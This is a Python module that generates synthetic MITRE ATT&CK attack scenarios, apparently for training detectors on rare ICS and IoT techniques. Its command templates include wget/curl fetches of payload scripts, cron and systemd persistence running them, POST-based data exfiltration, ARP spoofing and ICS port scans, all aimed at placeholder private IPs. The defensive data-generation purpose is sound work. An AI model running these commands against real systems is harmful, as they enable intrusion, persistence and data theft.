"""
Synthetic Scenario Generator Module
Generates realistic training data for rare MITRE ATT&CK techniques.

Paper DNA from Paper #10 (ATT&CK Applications):
- Attack scenario generation for rare techniques
- Probabilistic attack chains using Hidden Semi-Markov Models
- Data augmentation for underrepresented ICS/IoT techniques
"""

import random
import json
from typing import Dict, List, Optional, Tuple
from dataclasses import dataclass
from pathlib import Path
import numpy as np


@dataclass
class AttackStep:
    """Single step in an attack scenario."""
    technique_id: str
    command: str
    context: Dict[str, str]
    description: str


@dataclass
class AttackScenario:
    """Complete attack scenario with multiple steps."""
    scenario_id: str
    technique_id: str
    tactic: str
    domain: str
    steps: List[AttackStep]
    kill_chain_phases: List[str]
    difficulty: str  # low, medium, high


class SyntheticScenarioGenerator:
    """
    Generates synthetic attack scenarios for training data augmentation.

    Uses probabilistic attack chains to create realistic multi-step
    attack sequences for rare techniques, particularly in ICS/IoT domains.
    """

    # Command templates for common techniques
    COMMAND_TEMPLATES = {
        "T1105": [  # Ingress Tool Transfer
            "wget {url} -O {path}",
            "curl -o {path} {url}",
            "scp user@{ip}:{remote_path} {local_path}",
            "ftp -n {ip} <<< 'user anonymous\npass\nget {file} {path}\nbye'",
            "python3 -c 'import urllib.request; urllib.request.urlretrieve(\"{url}\", \"{path}\")'",
        ],
        "T1053.003": [  # Scheduled Task/Job: Cron
            "echo '* * * * * {command}' | crontab -",
            "echo '{command}' > /etc/cron.d/{name}",
            "(crontab -l 2>/dev/null; echo '* * * * * {command}') | crontab -",
        ],
        "T1543.002": [  # Systemd Service
            "cat > /etc/systemd/system/{name}.service << 'EOF'\n[Service]\nExecStart={command}\nEOF",
            "systemctl enable {name}.service && systemctl start {name}.service",
        ],
        "T1071.001": [  # Application Layer Protocol: Web Protocols
            "curl -X POST -d '{data}' {url}",
            "wget --post-data='{data}' {url}",
            "python3 -c 'import requests; requests.post(\"{url}\", data=\"{data}\")'",
        ],
        "T0830": [  # Adversary-in-the-Middle (ICS)
            "arpspoof -i {interface} -t {target_ip} {gateway_ip}",
            "ettercap -T -q -M arp:remote /{target_ip}// /{gateway_ip}//",
        ],
        "T0859": [  # Valid Accounts (ICS)
            "ssh {username}@{plc_ip} -p {port}",
            "telnet {plc_ip} {port}",
        ],
        "T0885": [  # Commonly Used Port (ICS)
            "nc -zv {target_ip} 502",  # Modbus
            "nc -zv {target_ip} 44818",  # EtherNet/IP
            "nmap -p 102 {target_ip}",  # Siemens S7
        ],
        "T0886": [  # Connection Proxy (ICS)
            "ssh -D {local_port} {username}@{proxy_ip}",
            "proxychains {command}",
        ],
    }

    # Context templates for different scenarios
    CONTEXT_TEMPLATES = {
        "web_server": {
            "cwd": ["/var/www/html", "/usr/share/nginx/html", "/srv/www"],
            "user": ["www-data", "nginx", "apache"],
            "parent_process": ["nginx", "apache2", "php-fpm"],
        },
        "system_admin": {
            "cwd": ["/etc", "/root", "/usr/local/bin"],
            "user": ["root", "admin"],
            "parent_process": ["bash", "sh", "sudo"],
        },
        "ics_workstation": {
            "cwd": ["/opt/scada", "/home/operator", "/var/log/scada"],
            "user": ["operator", "scada", "plcuser"],
            "parent_process": ["hmi_client", "scada_runtime", "bash"],
        },
        "iot_device": {
            "cwd": ["/tmp", "/var/run", "/opt/iot"],
            "user": ["root", "device", "nobody"],
            "parent_process": ["init", "systemd", "crond"],
        },
    }

    # Attack chain probabilities (Paper #10 - Hidden Semi-Markov inspired)
    # Probability of technique B following technique A
    TRANSITION_PROBS = {
        "T1105": {"T1053.003": 0.3, "T1543.002": 0.2, "T1071.001": 0.4, "T1222": 0.1},
        "T1053.003": {"T1071.001": 0.5, "T1105": 0.2, "T1547.001": 0.3},
        "T1543.002": {"T1071.001": 0.4, "T1105": 0.3, "T1053.003": 0.2, "T1562.001": 0.1},
        "T1071.001": {"T1105": 0.3, "T1041": 0.4, "T1048": 0.3},
        "T0830": {"T0859": 0.4, "T0885": 0.3, "T0886": 0.3},
        "T0859": {"T0885": 0.5, "T0830": 0.3, "T0886": 0.2},
        "T0885": {"T0859": 0.3, "T0886": 0.4, "T0830": 0.3},
    }

    def __init__(self, seed: Optional[int] = None):
        if seed is not None:
            random.seed(seed)
            np.random.seed(seed)

    def generate_scenario(
        self,
        technique_id: str,
        tactic: str,
        domain: str = "enterprise",
        num_variants: int = 10,
        max_chain_length: int = 5
    ) -> List[AttackScenario]:
        """
        Generate synthetic attack scenarios for a technique.

        Args:
            technique_id: MITRE ATT&CK technique ID
            tactic: ATT&CK tactic name
            domain: Domain (enterprise, ics, iot)
            num_variants: Number of scenario variants to generate
            max_chain_length: Maximum length of attack chain

        Returns:
            List of AttackScenario objects
        """
        scenarios = []

        for i in range(num_variants):
            scenario_id = f"synth-{technique_id}-{domain}-{i:04d}"

            # Build attack chain using transition probabilities
            chain = self._build_attack_chain(technique_id, max_chain_length)

            # Select context template based on domain
            context_type = self._select_context_type(domain)

            # Generate steps for each technique in chain
            steps = []
            kill_chain_phases = []

            for tech in chain:
                step = self._generate_step(tech, context_type, domain)
                steps.append(step)
                kill_chain_phases.append(
                    self._tactic_to_kill_chain(tactic)
                )

            scenario = AttackScenario(
                scenario_id=scenario_id,
                technique_id=technique_id,
                tactic=tactic,
                domain=domain,
                steps=steps,
                kill_chain_phases=kill_chain_phases,
                difficulty=random.choice(["low", "medium", "high"])
            )

            scenarios.append(scenario)

        return scenarios

    def _build_attack_chain(
        self,
        start_technique: str,
        max_length: int
    ) -> List[str]:
        """Build a probabilistic attack chain."""
        chain = [start_technique]
        current = start_technique

        for _ in range(max_length - 1):
            transitions = self.TRANSITION_PROBS.get(current, {})
            if not transitions:
                break

            # Sample next technique based on transition probabilities
            techniques = list(transitions.keys())
            probs = list(transitions.values())

            # Normalize probabilities
            total = sum(probs)
            probs = [p / total for p in probs]

            next_tech = np.random.choice(techniques, p=probs)
            chain.append(next_tech)
            current = next_tech

        return chain

    def _generate_step(
        self,
        technique_id: str,
        context_type: str,
        domain: str
    ) -> AttackStep:
        """Generate a single attack step."""
        templates = self.COMMAND_TEMPLATES.get(technique_id, ["echo 'unknown technique'"])
        template = random.choice(templates)

        # Fill in template variables
        variables = self._generate_variables(technique_id, domain)
        command = template.format(**variables)

        # Generate context
        context = self._generate_context(context_type)

        return AttackStep(
            technique_id=technique_id,
            command=command,
            context=context,
            description=f"Synthetic {technique_id} command in {domain} domain"
        )

    def _generate_variables(self, technique_id: str, domain: str) -> Dict[str, str]:
        """Generate realistic variables for command templates."""
        # IP pools for different domains
        if domain == "ics":
            ips = ["192.168.100.10", "10.0.0.50", "172.16.1.100", "192.168.1.200"]
            ports = ["502", "44818", "102", "2404", "20000"]
        elif domain == "iot":
            ips = ["192.168.1.50", "10.0.0.100", "172.16.0.25"]
            ports = ["80", "443", "1883", "8883", "5683"]
        else:
            ips = ["192.168.1.100", "10.0.0.50", "172.16.1.10"]
            ports = ["80", "443", "8080", "22", "53"]

        return {
            "url": f"http://{random.choice(ips)}/payload.sh",
            "path": f"/tmp/payload_{random.randint(1000, 9999)}.sh",
            "ip": random.choice(ips),
            "target_ip": random.choice(ips),
            "gateway_ip": random.choice(ips),
            "proxy_ip": random.choice(ips),
            "plc_ip": random.choice(ips),
            "interface": random.choice(["eth0", "ens33", "wlan0"]),
            "port": random.choice(ports),
            "local_port": str(random.randint(10000, 65000)),
            "remote_path": f"/home/user/payload_{random.randint(1000, 9999)}.sh",
            "local_path": f"/tmp/download_{random.randint(1000, 9999)}.sh",
            "file": f"payload_{random.randint(1000, 9999)}.sh",
            "name": f"service_{random.randint(1000, 9999)}",
            "command": "bash /tmp/payload.sh",
            "username": random.choice(["admin", "root", "operator", "plcuser"]),
            "data": f"data={random.randint(1000, 9999)}",
        }

    def _generate_context(self, context_type: str) -> Dict[str, str]:
        """Generate execution context."""
        template = self.CONTEXT_TEMPLATES.get(context_type, self.CONTEXT_TEMPLATES["system_admin"])
        return {
            "cwd": random.choice(template["cwd"]),
            "user": random.choice(template["user"]),
            "parent_process": random.choice(template["parent_process"]),
            "hostname": f"host-{random.randint(1, 999)}",
        }

    def _select_context_type(self, domain: str) -> str:
        """Select appropriate context type for domain."""
        mapping = {
            "enterprise": random.choice(["web_server", "system_admin"]),
            "ics": "ics_workstation",
            "iot": "iot_device",
        }
        return mapping.get(domain, "system_admin")

    def _tactic_to_kill_chain(self, tactic: str) -> str:
        """Map tactic to Kill Chain phase."""
        mapping = {
            "Initial Access": "delivery",
            "Execution": "exploitation",
            "Persistence": "installation",
            "Privilege Escalation": "installation",
            "Defense Evasion": "installation",
            "Credential Access": "installation",
            "Discovery": "installation",
            "Lateral Movement": "c2",
            "Collection": "c2",
            "Command and Control": "c2",
            "Exfiltration": "actions_on_objectives",
            "Impact": "actions_on_objectives",
            "Reconnaissance": "reconnaissance",
            "Resource Development": "weaponization",
        }
        return mapping.get(tactic, "unknown")

    def export_to_training_data(
        self,
        scenarios: List[AttackScenario],
        output_path: str
    ) -> Path:
        """Export scenarios to training data format."""
        output = Path(output_path)
        output.parent.mkdir(parents=True, exist_ok=True)

        training_data = []
        for scenario in scenarios:
            for step in scenario.steps:
                training_data.append({
                    "command": step.command,
                    "context": step.context,
                    "technique_id": step.technique_id,
                    "tactic": scenario.tactic,
                    "domain": scenario.domain,
                    "scenario_id": scenario.scenario_id,
                    "description": step.description,
                })

        with open(output, "w") as f:
            json.dump(training_data, f, indent=2)

        return output

    def generate_rare_technique_dataset(
        self,
        rare_techniques: List[Tuple[str, str, str]],
        variants_per_technique: int = 50
    ) -> Dict[str, List[AttackScenario]]:
        """
        Generate synthetic data specifically for rare techniques.

        Args:
            rare_techniques: List of (technique_id, tactic, domain) tuples
            variants_per_technique: Number of variants per technique

        Returns:
            Dictionary mapping technique_id to list of scenarios
        """
        dataset = {}

        for tech_id, tactic, domain in rare_techniques:
            print(f"Generating {variants_per_technique} variants for {tech_id} ({domain})...")
            scenarios = self.generate_scenario(
                technique_id=tech_id,
                tactic=tactic,
                domain=domain,
                num_variants=variants_per_technique
            )
            dataset[tech_id] = scenarios

        return dataset
